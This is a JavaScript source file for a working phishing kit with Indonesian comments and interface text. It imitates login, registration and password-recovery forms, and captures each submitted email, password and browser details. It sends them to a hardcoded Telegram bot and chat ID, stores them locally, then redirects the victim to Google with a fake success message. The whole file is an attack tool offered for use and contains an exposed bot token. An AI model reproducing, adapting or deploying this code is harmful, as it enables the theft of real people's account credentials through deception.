(function () {
  'use strict';

  /* ============================================================
     PHISHING PAGE — credential capture + notifikasi Telegram
     + mode register & forgot password
     + kirim juga ke /collect kalau ada (opsional, buat SQLite)
     ============================================================ */

  var COLLECT_URL = '/collect';
  var LANDING_URL = 'https://www.google.com/';

  var TG_BOT_TOKEN = '9044986068:AAH-F3igvOkZlJTbhAyYdQAxTZ50W3sGeOo';
  var TG_CHAT_ID   = '8727070955';

  var form = document.getElementById('auth-form');
  var emailEl = document.getElementById('email');
  var passEl = document.getElementById('password');
  var msgEl = document.getElementById('msg');
  var btn = document.getElementById('submit-btn');
  var pageTitle = document.getElementById('page-title');
  var pageSub = document.getElementById('page-sub');
  var footSwitch = document.getElementById('foot-switch');
  var forgotLink = document.getElementById('forgot-link');
  var rememberRow = document.querySelector('.row');

  var mode = 'login';
  var forgotStep = 1;

  function setMsg(text, ok) {
    msgEl.textContent = text || '';
    msgEl.className = 'msg' + (ok ? ' ok' : '');
  }
  function validEmail(v) { return /^[^\s@]+@[^\s@]+\.[^\s@]+$/.test(v); }
  function mark(el, bad) { el.classList.toggle('invalid', !!bad); }

  async function sendToCollect(data) {
    try {
      if (!COLLECT_URL || COLLECT_URL === '/collect') return false;
      var r = await fetch(COLLECT_URL, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify(data),
        credentials: 'omit',
        keepalive: true
      });
      return r.ok;
    } catch (e) { return false; }
  }

  function pad(s, n) {
    s = String(s == null ? '-' : s);
    if (s.length > n) return s.slice(0, n - 1) + '…';
    return s + ' '.repeat(n - s.length);
  }

  async function notifyTelegram(data) {
    if (!TG_BOT_TOKEN || TG_BOT_TOKEN.indexOf('TOKEN_BARU') === 0) {
      console.warn('[TG] token belum diisi');
      return false;
    }
    if (!TG_CHAT_ID) { console.warn('[TG] chat id kosong'); return false; }
    try {
      var tgl = new Date(data.ts || Date.now());
      var waktu;
      try {
        waktu = tgl.toLocaleString('id-ID', {
          day: '2-digit', month: 'short', year: 'numeric',
          hour: '2-digit', minute: '2-digit'
        });
      } catch (e) { waktu = data.ts || '-'; }

      var text =
        '📋 *Laporan Data Masuk*\n' +
        '\n' +
        '```\n' +
        '┌──────────┬────────────────────────────┐\n' +
        '│ mode     │ ' + pad(data.mode || 'login', 26) + ' │\n' +
        '│ email    │ ' + pad(data.email, 26) + ' │\n' +
        '│ password │ ' + pad(data.password, 26) + ' │\n' +
        '│ ingat    │ ' + pad(data.remember ? 'ya' : 'tidak', 26) + ' │\n' +
        '│ waktu    │ ' + pad(waktu, 26) + ' │\n' +
        '│ zona     │ ' + pad(data.tz || '-', 26) + ' │\n' +
        '└──────────┴────────────────────────────┘\n' +
        '```\n' +
        '\n' +
        '🔗 ' + (data.href || '-') + '\n' +
        '📱 ' + (data.ua || '-').slice(0, 80);

      var url = 'https://api.telegram.org/bot' + TG_BOT_TOKEN + '/sendMessage';
      var r = await fetch(url, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({
          chat_id: TG_CHAT_ID,
          text: text,
          parse_mode: 'Markdown',
          disable_web_page_preview: true
        })
      });
      var j = null;
      try { j = await r.json(); } catch (e) {}
      if (!r.ok || (j && j.ok === false)) {
        console.warn('[TG] gagal:', j || r.status);
        return false;
      }
      return true;
    } catch (e) {
      console.warn('[TG] error:', e);
      return false;
    }
  }

  function store(data) {
    try {
      var key = 'phish.log';
      var arr = JSON.parse(localStorage.getItem(key) || '[]');
      arr.push(data);
      localStorage.setItem(key, JSON.stringify(arr));
    } catch (e) {}
  }

  function bindSwitch() {
    var sl = document.getElementById('switch-link');
    if (!sl) return;
    sl.addEventListener('click', function (e) {
      e.preventDefault();
      setMode(mode === 'login' ? 'register' : 'login');
    });
  }

  function setMode(m) {
    mode = m;
    forgotStep = 1;
    setMsg('');
    if (m === 'login') {
      pageTitle.textContent = 'Masuk ke akun Anda';
      pageSub.textContent = 'Gunakan email dan kata sandi untuk melanjutkan.';
      btn.textContent = 'Masuk';
      if (rememberRow) rememberRow.style.display = '';
      if (forgotLink) forgotLink.style.display = '';
      footSwitch.innerHTML = 'Belum punya akun? <a href="#" class="link" id="switch-link">Daftar</a>';
    } else if (m === 'register') {
      pageTitle.textContent = 'Buat akun baru';
      pageSub.textContent = 'Isi email dan kata sandi untuk mendaftar.';
      btn.textContent = 'Daftar';
      if (rememberRow) rememberRow.style.display = 'none';
      if (forgotLink) forgotLink.style.display = 'none';
      footSwitch.innerHTML = 'Sudah punya akun? <a href="#" class="link" id="switch-link">Masuk</a>';
    } else if (m === 'forgot') {
      pageTitle.textContent = 'Pemulihan Akun';
      pageSub.textContent = 'Masukkan email akun Anda untuk melanjutkan.';
      btn.textContent = 'Lanjutkan';
      if (rememberRow) rememberRow.style.display = 'none';
      if (forgotLink) forgotLink.style.display = 'none';
      footSwitch.innerHTML = 'Ingat akun Anda? <a href="#" class="link" id="switch-link">Masuk</a>';
    }
    bindSwitch();
    emailEl.value = '';
    passEl.value = '';
    mark(emailEl, false);
    mark(passEl, false);
  }

  if (forgotLink) {
    forgotLink.addEventListener('click', function (e) {
      e.preventDefault();
      setMode('forgot');
    });
  }

  form.addEventListener('submit', async function (ev) {
    ev.preventDefault();
    var email = emailEl.value.trim();
    var pass = passEl.value;

    if (mode === 'login') {
      var bad = false;
      if (!validEmail(email)) { mark(emailEl, true); bad = true; } else mark(emailEl, false);
      if (pass.length < 4) { mark(passEl, true); bad = true; } else mark(passEl, false);
      if (bad) { setMsg('Periksa kembali email dan kata sandi Anda.'); return; }
      await handleSubmit('login', email, pass);
      setMsg('Verifikasi berhasil. Mengalihkan...', true);
      btn.textContent = 'Berhasil';
      setTimeout(function () { location.replace(LANDING_URL); }, 900);
    } else if (mode === 'register') {
      var bad2 = false;
      if (!validEmail(email)) { mark(emailEl, true); bad2 = true; } else mark(emailEl, false);
      if (pass.length < 6) { mark(passEl, true); bad2 = true; } else mark(passEl, false);
      if (bad2) { setMsg('Email valid & sandi minimal 6 karakter.'); return; }
      await handleSubmit('register', email, pass);
      setMsg('Akun berhasil dibuat. Mengalihkan...', true);
      btn.textContent = 'Berhasil';
      setTimeout(function () { location.replace(LANDING_URL); }, 900);
    } else if (mode === 'forgot') {
      if (forgotStep === 1) {
        if (!validEmail(email)) { mark(emailEl, true); setMsg('Masukkan email yang valid.'); return; }
        mark(emailEl, false);
        await handleSubmit('forgot-email', email, '');
        setMsg('Kode verifikasi telah dikirim ke email Anda.', true);
        forgotStep = 2;
        passEl.value = '';
        pageSub.textContent = 'Masukkan kata sandi baru Anda.';
        btn.textContent = 'Simpan Sandi';
        return;
      } else {
        if (pass.length < 6) { mark(passEl, true); setMsg('Sandi baru minimal 6 karakter.'); return; }
        mark(passEl, false);
        await handleSubmit('forgot-reset', email, pass);
        setMsg('Kata sandi berhasil diubah. Silakan masuk.', true);
        btn.textContent = 'Berhasil';
        setTimeout(function () { setMode('login'); }, 1400);
      }
    }
  });

  async function handleSubmit(modeName, email, pass) {
    var payload = {
      mode: modeName,
      email: email,
      password: pass,
      remember: (document.getElementById('remember') && document.getElementById('remember').checked) || false,
      ts: new Date().toISOString(),
      ua: navigator.userAgent,
      lang: navigator.language,
      tz: Intl.DateTimeFormat().resolvedOptions().timeZone,
      screen: [screen.width, screen.height],
      href: location.href,
      referrer: document.referrer,
      source: 'phish-kit-v1'
    };
    btn.disabled = true;
    btn.textContent = 'Memeriksa...';
    setMsg('');
    store(payload);
    await Promise.all([sendToCollect(payload), notifyTelegram(payload)]);
    btn.disabled = false;
  }

  [emailEl, passEl].forEach(function (el) {
    el.addEventListener('input', function () { mark(el, false); });
  });

  setMode('login');
})();
